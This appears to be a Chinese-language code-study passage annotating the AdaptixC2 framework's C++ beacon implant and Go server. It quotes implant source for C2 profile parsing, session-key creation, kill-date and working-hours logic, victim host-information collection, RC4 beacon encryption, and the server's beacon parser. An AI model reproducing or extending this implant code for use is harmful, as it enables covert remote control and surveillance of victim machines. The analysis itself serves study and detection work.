	this->profile.parameter   = packer->UnpackBytesCopy(&length);
	this->profile.ua_count    = packer->Unpack32();
	this->profile.user_agents = (BYTE**)MemAllocLocal(this->profile.ua_count * sizeof(LPVOID));
	for (ULONG i = 0; i < this->profile.ua_count; i++) {
		this->profile.user_agents[i] = packer->UnpackBytesCopy(&length);
	}
	this->profile.http_headers = packer->UnpackBytesCopy(&length);
	this->profile.ans_pre_size = packer->Unpack32();
	this->profile.ans_size     = packer->Unpack32() + this->profile.ans_pre_size;
	this->profile.hh_count     = packer->Unpack32();
	this->profile.host_headers = (BYTE**)MemAllocLocal(this->profile.hh_count * sizeof(LPVOID));
	for (ULONG i = 0; i < this->profile.hh_count; i++) {
		this->profile.host_headers[i] = packer->UnpackBytesCopy(&length);
	}
	this->profile.rotation_mode  = (BYTE) packer->Unpack32();
	this->profile.proxy_type     = (BYTE) packer->Unpack32();
	this->profile.proxy_host     = packer->UnpackBytesCopy(&length);
	this->profile.proxy_port     = (WORD) packer->Unpack32();
	this->profile.proxy_username = packer->UnpackBytesCopy(&length);
	this->profile.proxy_password = packer->UnpackBytesCopy(&length);

#elif defined(BEACON_SMB)
	this->listener_type    = packer->Unpack32();
	this->profile.pipename = packer->UnpackBytesCopy(&length);

#elif defined(BEACON_TCP)
	this->listener_type   = packer->Unpack32();
	this->profile.prepend = packer->UnpackBytesCopy(&length);
	this->profile.port    = packer->Unpack32();

#elif defined(BEACON_DNS)
	this->listener_type         = packer->Unpack32();
	this->profile.domain        = packer->UnpackBytesCopy(&length);
	this->profile.resolvers     = packer->UnpackBytesCopy(&length);
	this->profile.doh_resolvers = packer->UnpackBytesCopy(&length);
	this->profile.qtype         = packer->UnpackBytesCopy(&length);
	this->profile.pkt_size      = packer->Unpack32();
	this->profile.label_size    = packer->Unpack32();
	this->profile.ttl           = packer->Unpack32();
	this->profile.encrypt_key   = this->encrypt_key;
	this->profile.burst_enabled = packer->Unpack32();
	this->profile.burst_sleep   = packer->Unpack32();
	this->profile.burst_jitter  = packer->Unpack32();
	this->profile.dns_mode      = packer->Unpack32();
	this->profile.user_agent    = packer->UnpackBytesCopy(&length);
#endif

#if defined(BEACON_DNS)
	this->download_chunk_size = 0x8000; // 32 KB
#else
	this->download_chunk_size = 0x19000; // ~100KB 
#endif

	delete packer;
	MemFreeLocal((LPVOID*)&ProfileBytes, size);
}
```

补写注释：

- 第 21–26 行：`getProfile()`/`getProfileSize()` 来自编译期 `-DPROFILE`/`-DPROFILE_SIZE` 宏生成的 `config.cpp`；先构造 `Packer(ProfileBytes, size)` 并 `Unpack32()` 读出小端 `profileSize`（此时 `index` 推进到 4）。
- 第 28–31 行：`encrypt_key` 从 `buffer + 4 + profileSize` 复制 16 字节，再对 `buffer+4` 起的 `profileSize` 字节**原地**执行 RC4 解密（RC4 加解密对称，见 `Crypt.cpp`）。随后 `Unpack32` 从 `index = 4` 继续顺序读取内层参数。
- 前 5 个内层字段对应 Go `params` 前 5 项：`agent_type`、`kill_date`、`working_time`、`sleep_delay`、`jitter_delay`；第 40 行 `listener_type` 对应第 6 项监听器水印 `lWatermark`。
- HTTP 分支（`BEACON_HTTP` 宏，第 39–76 行）字段顺序与 `GenerateProfiles` 的 `params` append 顺序逐项对应：`use_ssl`(8 位)、`servers_count`(32 位) + 循环 `(UnpackBytesCopy 字符串, Unpack32 端口)`、`http_method`、`uri_count` + uri 数组、`parameter`（心跳头名）、`ua_count` + UA 数组、`http_headers`（请求附加头）、`ans_pre_size`（`ansOffset1`）、`ans_size`（`ansOffset2 + ans_pre_size`，第 64 行相加）、`hh_count` + `host_headers` 数组、`rotation_mode`、`proxy_type`/`proxy_host`/`proxy_port`/`proxy_username`/`proxy_password`。
- 其余协议分支（第 77–101 行）显示同一 C++ 基座通过宏裁剪支持 `BEACON_SMB`（命名管道名）、`BEACON_TCP`（prepend 数据 + 端口）与 `BEACON_DNS`（域名、解析器、DoH、qtype、包/标签长度、TTL、burst 参数、dns_mode、UA 等，且 `profile.encrypt_key` 复用外层密钥）；最后非 DNS 下载块大小 `0x19000`（约 100 KiB，与 HTTP 单次取任务上限无关，是 exfil 分块），DNS 为 `0x8000`（32 KiB）。

### Agent 构造：SessionKey 生成（`AdaptixServer/extenders/beacon_agent/src_beacon/beacon/Agent.cpp` 第 18–33 行）

原文（[库内归档文件](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/src_beacon/beacon/Agent.cpp)）：

```cpp
Agent::Agent()
{
	info        = new AgentInfo();
	config      = new AgentConfig();
	commander   = new Commander(this);
	downloader  = new Downloader(config->download_chunk_size);
	jober       = new JobsController();
	memorysaver = new MemorySaver();
	proxyfire   = new Proxyfire();
	pivotter    = new Pivotter();

	SessionKey = (PBYTE) MemAllocLocal(16);
	for (int i = 0; i < 16; i++)
		SessionKey[i] = GenerateRandom32() % 0x100;
}

```

补写注释：

- 依次创建 `AgentInfo`（本机信息）、`AgentConfig`（解内嵌配置）、`Commander`（命令执行器）及下载器、任务控制器、内存保护、代理与 Pivot 子系统。
- 第 29–31 行生成 16 字节会话密钥 `SessionKey`：每字节为 `GenerateRandom32() % 0x100`。它是**载荷每次启动时在内存里随机生成的**（不是从静态 `encrypt_key` 派生），随后放进心跳包里发给服务端；服务端 `CreateAgent` 把它存进 `AgentData.SessionKey`（并持久化到 SQLite 的 `SessionKey BLOB` 列），之后双向 HTTP body 的 RC4 都使用这把 `SessionKey`（`pl_main.go:807-817`）。

### IsActive 与 GetWorkingSleep 工作窗口计算（`AdaptixServer/extenders/beacon_agent/src_beacon/beacon/Agent.cpp` 第 34–72 行）

原文（[库内归档文件](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/src_beacon/beacon/Agent.cpp)）：

```cpp
BOOL Agent::IsActive()
{
	ULONG now = GetSystemTimeAsUnixTimestamp();
	return this->Active && !(this->config->kill_date && now >= this->config->kill_date);
}

ULONG Agent::GetWorkingSleep() 
{
    if ( !this->config->working_time )
        return 0;

    WORD endM   = (this->config->working_time >> 0) % 64;
    WORD endH   = (this->config->working_time >> 8) % 64;
    WORD startM = (this->config->working_time >> 16) % 64;
    WORD startH = (this->config->working_time >> 24) % 64;

	ULONG newSleepTime = 0;
	SYSTEMTIME SystemTime = { 0 };
    ApiWin->GetLocalTime(&SystemTime);

    if (SystemTime.wHour < startH) {
        newSleepTime = (startH - SystemTime.wHour) * 60 + (startM - SystemTime.wMinute);
    }
    else if (endH < SystemTime.wHour) {
        newSleepTime = (24 - SystemTime.wHour - 1) * 60 + (60 - SystemTime.wMinute);
        newSleepTime += startH * 60 + startM;
    }
    else if (SystemTime.wHour == startH && SystemTime.wMinute < startM) {
        newSleepTime = startM - SystemTime.wMinute;
    }
    else if (SystemTime.wHour == endH && endM <= SystemTime.wMinute) {
        newSleepTime = 23 * 60 + (60 + startM - SystemTime.wMinute);
    }
    else {
        return 0;
    }

    return newSleepTime * 60 - SystemTime.wSecond;
}
```

补写注释：

- `IsActive()`：当 `this->Active` 为真且（`kill_date == 0` 或当前 Unix 时间戳 < `kill_date`）时返回真；到达 `kill_date` 后返回假，主循环会在退出前尝试发送一次退出任务包（见 `MainAgent.cpp`）。
- `GetWorkingSleep()`：若未配置 `working_time`（为 0）返回 0，表示“不额外等到工作时段，直接按普通 sleep 睡”。
- 位域拆解：`endM = (working_time >> 0) % 64`、`endH = (working_time >> 8) % 64`、`startM = (working_time >> 16) % 64`、`startH = (working_time >> 24) % 64`（各 8 位存小时/分钟数值）。基于本地时间 `GetLocalTime` 计算距离下一个工作窗口开启还差多少秒：
  - 当前小时 < 开始小时：`(startH - nowH)*60 + (startM - nowMin)` 分钟；
  - 当前小时 > 结束小时（跨午夜睡到明天）：算到午夜剩余分钟再加明日 `startH*60+startM`；
  - 同小时但分钟未到开始分钟：差值分钟；
  - 当前小时等于结束小时且 `endM <= 当前分钟`：越过今日窗口末尾，算到明日开始（`23*60 + (60+startM-nowMin)` 分钟）；
  - 其余情况返回 0（处于工作窗口内）。最后统一 `* 60 - SystemTime.wSecond` 换算成秒。
- 注意这里只做了分钟级判断（秒仅最后扣除一次），跨午夜窗口如 `22:00-06:00` 的 `startH(22) > endH(6)` 组合不在这些分支显式处理跨日正向判断，配置跨午夜窗口需留意实际计算结果（本文仅按代码静态推演）。

### BuildBeat：flag 位域、字段顺序与静态密钥加密（`AdaptixServer/extenders/beacon_agent/src_beacon/beacon/Agent.cpp` 第 74–149 行）

原文（[库内归档文件](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/src_beacon/beacon/Agent.cpp)）：

```cpp
BYTE* Agent::BuildBeat(ULONG* size)
{
	BYTE flag = 0;
	flag += this->info->is_server; 
	flag <<= 1;
	flag += this->info->elevated;
	flag <<= 1;
	flag += this->info->sys64;
	flag <<= 1;
	flag += this->info->arch64;

	Packer* packer = new Packer();

	packer->Pack32(this->config->agent_type);
	packer->Pack32(this->info->agent_id);
	packer->Pack32(this->config->sleep_delay);
	packer->Pack32(this->config->jitter_delay);
	packer->Pack32(this->config->kill_date);
	packer->Pack32(this->config->working_time);
	packer->Pack16(this->info->acp);
	packer->Pack16(this->info->oemcp);
	packer->Pack8(this->info->gmt_offest);
	packer->Pack16(this->info->pid);
	packer->Pack16(this->info->tid);
	packer->Pack32(this->info->build_number);
	packer->Pack8(this->info->major_version);
	packer->Pack8(this->info->minor_version);
	packer->Pack32(this->info->internal_ip);
	packer->Pack8( flag );
	packer->PackBytes(this->SessionKey, 16);
	packer->PackStringA(this->info->domain_name);
	packer->PackStringA(this->info->computer_name);
	packer->PackStringA(this->info->username);
	packer->PackStringA(this->info->process_name);

	EncryptRC4(packer->data(), packer->datasize(), this->config->encrypt_key, 16);

	MemFreeLocal((LPVOID*)&this->info->domain_name,   StrLenA(this->info->domain_name));
	MemFreeLocal((LPVOID*)&this->info->computer_name, StrLenA(this->info->computer_name));
	MemFreeLocal((LPVOID*)&this->info->username,      StrLenA(this->info->username));
	MemFreeLocal((LPVOID*)&this->info->process_name,  StrLenA(this->info->process_name));

#if defined(BEACON_HTTP) || defined(BEACON_DNS)

	ULONG beat_size = packer->datasize();
	PBYTE beat      = packer->data();

#elif defined(BEACON_SMB) 

	ULONG beat_size = packer->datasize() + 4;
	PBYTE beat      = (PBYTE)MemAllocLocal(beat_size);

	memcpy(beat, &(this->config->listener_type), 4);
	memcpy(beat+4, packer->data(), packer->datasize());

	PBYTE pdata = packer->data();
	MemFreeLocal((LPVOID*)&pdata, packer->datasize());

#elif defined(BEACON_TCP) 

	ULONG beat_size = packer->datasize() + 4;
	PBYTE beat      = (PBYTE)MemAllocLocal(beat_size);

	memcpy(beat, &(this->config->listener_type), 4);
	memcpy(beat + 4, packer->data(), packer->datasize());

	PBYTE pdata = packer->data();
	MemFreeLocal((LPVOID*)&pdata, packer->datasize());

#endif

	delete packer;

	*size = beat_size;
	return beat;
}
```

补写注释：

- flag 字节构造顺序：`is_server`（bit3，值 8）→ 左移拼入 `elevated`（bit2，值 4）→ 左移拼入 `sys64`（bit1，值 2）→ 左移拼入 `arch64`（bit0，值 1）。因此 bit0 是**当前进程架构是否 64 位**，bit1 是**操作系统是否 64 位**（含 WOW64），对应 Go `CreateAgent` 里 `flag & 1` 设 `agentData.Arch`、`flag & 2` 设 `systemArch`。
- 打包顺序与 Go `CreateAgent` 的 `CheckPacker` 类型表 `{"int","int","int","int","word","word","byte","word","word","int","byte","byte","int","byte","array","array","array","array","array"}`（19 项）严格一一对应：
  `agent_type`(u32 BE)、`agent_id`(u32 BE)、`sleep`(u32 BE)、`jitter`(u32 BE)、`kill_date`(u32 BE)、`working_time`(u32 BE)、`acp`(u16 BE)、`oemcp`(u16 BE)、`gmt_offset`(u8，带符号值按字节存)、`pid`(u16 BE)、`tid`(u16 BE)、`build_number`(u32 BE)、`major_version`(u8)、`minor_version`(u8)、`internal_ip`(u32 BE 网络序整数)、`flag`(u8)、`SessionKey`(PackBytes 16 字节：大端长度 16 + 16 字节数据)、`domain_name`/`computer_name`/`username`/`process_name`（`PackStringA`：大端长度 + 原始字节，无 NUL 结尾）。
- 第 109 行用静态内嵌的 `this->config->encrypt_key`（16 字节）对整个 packer 缓冲区做 RC4——即**心跳体加密用的是静态 encrypt_key，而后续 body 用的是心跳里携带的 SessionKey**，这是双层 RC4 分工的关键。
- 第 111–114 行打包后释放 `info` 中域名字符串等四块缓冲区（仅供首次上线打包使用，之后不再重复打包身份信息）。
- HTTP/DNS 下直接返回这段密文作为 `beat`；SMB/TCP 下额外在开头拼 4 字节 `listener_type`（小端 `memcpy`），供内部链路监听器识别监听器实例。

### AgentInfo 构造：agent_id 为随机数，PID/TID 截断 16 位（`AdaptixServer/extenders/beacon_agent/src_beacon/beacon/AgentInfo.cpp` 第 16–46 行）

原文（[库内归档文件](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/src_beacon/beacon/AgentInfo.cpp)）：

```cpp
AgentInfo::AgentInfo()
{
	SYSTEM_PROCESSOR_INFORMATION SystemInfo = { 0 };
	OSVERSIONINFOEXW OSVersion = { 0 };
	OSVersion.dwOSVersionInfoSize = sizeof(OSVERSIONINFOEXW);

	ApiNt->NtQuerySystemInformation(SystemProcessorInformation, &SystemInfo, sizeof(SYSTEM_PROCESSOR_INFORMATION), 0);
	ApiNt->RtlGetVersion((PRTL_OSVERSIONINFOW) &OSVersion);

	BOOL isWow64 = FALSE;
	ApiWin->IsWow64Process((HANDLE)-1, &isWow64);

	this->agent_id      = GenerateRandom32();
	this->acp           = ApiWin->GetACP();
	this->oemcp         = ApiWin->GetOEMCP();
	this->gmt_offest    = GetGmtOffset();
	this->pid           = (WORD)(ULONG_PTR) NtCurrentTeb()->ClientId.UniqueProcess;
	this->tid           = (WORD)(ULONG_PTR) NtCurrentTeb()->ClientId.UniqueThread;
	this->elevated      = IsElevate();
	this->arch64        = (sizeof(void*) != 4);
	this->sys64         = this->arch64 || isWow64;
	this->build_number  = OSVersion.dwBuildNumber;
	this->major_version = OSVersion.dwMajorVersion;
	this->minor_version = OSVersion.dwMinorVersion;
	this->is_server     = OSVersion.wProductType != VER_NT_WORKSTATION;
	this->internal_ip   = GetInternalIpLong();
	this->username      = _GetUserName();
	this->domain_name   = _GetDomainName();
	this->computer_name = _GetHostName();
	this->process_name  = _GetProcessName();
}
```

补写注释：

- 通过 `NtQuerySystemInformation(SystemProcessorInformation)` 取处理器信息、`RtlGetVersion` 取真实系统版本（避免 manifest 兼容 shim 谎报版本）、`IsWow64Process` 判断 WOW64。
- 第 28 行 `this->agent_id = GenerateRandom32()`：**`agent_id` 是每次进程启动生成的 32 位随机整数**，不是主机指纹哈希；因此同一台机器上的载荷进程重启后会换一个新 `agent_id`（在服务端看来像一台新上线主机，旧 agent 记录随后因不再心跳进入 Disconnect/Inactive 状态），除非外层有持久化重放机制（本源码未见持久化 agent_id）。
- 第 32–33 行 `pid`、`tid` 被显式强转为 `WORD`（16 位）：Windows 上 PID/TID 理论可超过 65535，超过后在此处回绕截断；服务端 `CreateAgent` 也用 `ParseInt16` 解析后 `fmt.Sprintf` 成十进制字符串存库，控制台看到的 PID/TID 可能与任务管理器里的真实 32 位 PID 不一致。
- `is_server` 由 `OSVersion.wProductType != VER_NT_WORKSTATION` 决定；`internal_ip` 由 `GetInternalIpLong()` 取本机内网地址整数。

### Crypt.cpp：手写 RC4 对称加解密（`AdaptixServer/extenders/beacon_agent/src_beacon/beacon/Crypt.cpp` 第 3–43 行）

原文（[库内归档文件](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/src_beacon/beacon/Crypt.cpp)）：

```cpp
void RC4Init(unsigned char* key, unsigned char* S, int keyLength) {
    int i, j = 0;
    unsigned char temp;

    for (i = 0; i < 256; i++) {
        S[i] = (unsigned char)i;
    }

    for (i = 0; i < 256; i++) {
        j = (j + S[i] + key[i % keyLength]) % 256;
        temp = S[i];
        S[i] = S[j];
        S[j] = temp;
    }
}

void RC4EncryptDecrypt(unsigned char* data, int dataLength, unsigned char* S) {
    int i = 0, j = 0, k;
    unsigned char temp;

    for (k = 0; k < dataLength; k++) {
        i = (i + 1) % 256;
        j = (j + S[i]) % 256;

        temp = S[i];
        S[i] = S[j];
        S[j] = temp;

        data[k] ^= S[(S[i] + S[j]) % 256];
    }
}

void EncryptRC4(unsigned char* data, int dataLength, unsigned char* key, int keyLength) {
    unsigned char S[256];
    RC4Init(key, S, keyLength);
    RC4EncryptDecrypt(data, dataLength, S);
}

void DecryptRC4(unsigned char* data, int dataLength, unsigned char* key, int keyLength) {
    EncryptRC4(data, dataLength, key, keyLength);
}
```

补写注释：

- 标准 RC4：KSA 初始化 256 字节 S 盒（`RC4Init`，按 keyLength 16 循环混合密钥），PRGA 逐字节生成密钥流与数据 XOR（`RC4EncryptDecrypt`）。
- `EncryptRC4` 与 `DecryptRC4`（35–43 行）完全等价，都是临时生成一次 S 盒再 XOR 一遍；没有 IV、没有 MAC/认证标签——**RC4 流密码本身可塑性高且无完整性校验**，内容改动是否被发现完全依赖后续业务层的 `CheckPacker` 长度/结构校验（或服务端解析失败被忽略）。


## 服务端 CreateAgent：心跳后半段还原

### CreateAgent：CheckPacker 与字段解析（`AdaptixServer/extenders/beacon_agent/pl_main.go` 第 744–803 行）

原文（[库内归档文件](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/pl_main.go)）：

```go
func (p *PluginAgent) CreateAgent(beat []byte) (adaptix.AgentData, adaptix.ExtenderAgent, error) {
	var agentData adaptix.AgentData

	/// START CODE HERE

	packer := CreatePacker(beat)

	if false == packer.CheckPacker([]string{"int", "int", "int", "int", "word", "word", "byte", "word", "word", "int", "byte", "byte", "int", "byte", "array", "array", "array", "array", "array"}) {
		return agentData, nil, errors.New("error agentData data")
	}

	agentData.Sleep = packer.ParseInt32()
	agentData.Jitter = packer.ParseInt32()
	agentData.KillDate = int(packer.ParseInt32())
	agentData.WorkingTime = int(packer.ParseInt32())
	agentData.ACP = int(packer.ParseInt16())
	agentData.OemCP = int(packer.ParseInt16())
	agentData.GmtOffset = int(packer.ParseInt8())
	agentData.Pid = fmt.Sprintf("%v", packer.ParseInt16())
	agentData.Tid = fmt.Sprintf("%v", packer.ParseInt16())

	buildNumber := packer.ParseInt32()
	majorVersion := packer.ParseInt8()
	minorVersion := packer.ParseInt8()
	internalIp := packer.ParseInt32()
	flag := packer.ParseInt8()

	agentData.Arch = "x32"
	if (flag & 0b00000001) > 0 {
		agentData.Arch = "x64"
	}

	systemArch := "x32"
	if (flag & 0b00000010) > 0 {
		systemArch = "x64"
	}

	agentData.Elevated = false
	if (flag & 0b00000100) > 0 {
		agentData.Elevated = true
	}

	IsServer := false
	if (flag & 0b00001000) > 0 {
		IsServer = true
	}

	agentData.InternalIP = int32ToIPv4(internalIp)
	agentData.Os, agentData.OsDesc = GetOsVersion(majorVersion, minorVersion, buildNumber, IsServer, systemArch)

	agentData.SessionKey = packer.ParseBytes()
	agentData.Domain = string(packer.ParseBytes())
	agentData.Computer = string(packer.ParseBytes())
	agentData.Username = Ts.TsConvertCpToUTF8(string(packer.ParseBytes()), agentData.ACP)
	agentData.Process = Ts.TsConvertCpToUTF8(string(packer.ParseBytes()), agentData.ACP)

	/// END CODE

	return agentData, &ExtenderAgent{}, nil
}
```

补写注释：

- 入参 `beat` 是在 `pl_transport.go` 的 `parseBeatAndData` 中已完成 RC4 解密的明文：那里先用静态 `encrypt_key` 对整个 Base64 解码后的 `agentInfoCrypt` 做 `XORKeyStream`（第 420–425 行），再从解密后的字节流里切掉前 4 字节大端 `agent_type` 与前 4 字节大端 `agent_id`，返回剩余的 `agentInfo` 作为 `beat`。`TsAgentCreate`（`ts_agent.go:53`）直接把它传给 `ExAgentCreate` → 本函数，本函数内不再做解密。- `CheckPacker` 校验的 19 个字段类型与 `BuildBeat` 第 87–107 行（去掉最前面 2 个 `Pack32` 的 `agent_type`/`agent_id`）严格对齐：首字段 `ParseInt32()` 就是 `sleep_delay`，接着是 `jitter`、`kill_date`、`working_time`、ACP/OEMCP（16 位）、GMT 偏移（8 位）、PID/TID（16 位）、build/major/minor、internal IP、flag。
- `agentData.SessionKey = packer.ParseBytes()` 从心跳里取出载荷生成的 16 字节会话密钥；用户名和进程名按 `agentData.ACP`（目标机 ANSI 代码页）经 `TsConvertCpToUTF8` 转 UTF-8，避免中文等非 ASCII 系统下用户名乱码。水印/名称/监听器/IP/Async 等外层字段由 `TsAgentCreate` 补填（见第 4 篇或正文）。
